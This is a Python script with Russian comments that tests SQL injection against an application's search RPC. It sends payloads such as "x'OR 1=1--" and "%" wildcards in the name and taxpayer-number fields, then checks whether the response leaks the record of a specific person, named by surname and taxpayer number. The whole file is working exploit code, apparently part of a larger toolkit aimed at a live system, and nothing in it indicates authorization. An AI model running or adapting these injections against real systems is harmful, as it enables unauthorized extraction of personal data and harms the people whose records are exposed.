"""Проверка: возвращает ли приложение данные строки (прямой канал вместо слепого).

Три сценария:
  1. штатный поиск — ФИО и УНП существуют, подстановки нет;
  2. ФИО = '%' — LIKE приложения превращается в '%%%' и совпадает со всем;
  3. ФИО = '%' плюс инъекция без комментария — хвост запроса (LIKE) остаётся.

Если хоть один сценарий вернёт имя/строку в теле ответа, слепой канал не нужен:
запись читается за один запрос.
"""
import sys
import os

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import rows
from rpc import build_frame

REAL_FIO = 'Лесковская'
REAL_UNP = '100682474'

CASES = [
    ('штатный поиск', REAL_FIO, REAL_UNP),
    ("ФИО='%'", '%', REAL_UNP),
    ("ФИО='%' + инъекция без --", '%', "x'OR 1=1 AND '1'='1"),
    ("ФИО='%' + инъекция с --", '%', "x'OR 1=1--"),
    ("ФИО='Лесковская' + инъекция без --", REAL_FIO, "x'OR 1=1 AND '1'='1"),
    ("ФИО=Тест (как сейчас) + инъекция без --", rows.FIO, "x'OR 1=1 AND '1'='1"),
]

for label, fio, unp in CASES:
    try:
        st, data, el = rows.post(build_frame(fio, unp), timeout=60)
        text = data.decode('utf8', 'replace')
        hit = 'ЛЕСКОВСКАЯ' in text.upper()
        print('%-38s %3dB %.2fs  имя_в_ответе=%s' % (label, len(data), el, hit))
        print('    %s' % text[:220])
    except Exception as e:
        print('%-38s ОШИБКА %s' % (label, e))
    sys.stdout.flush()
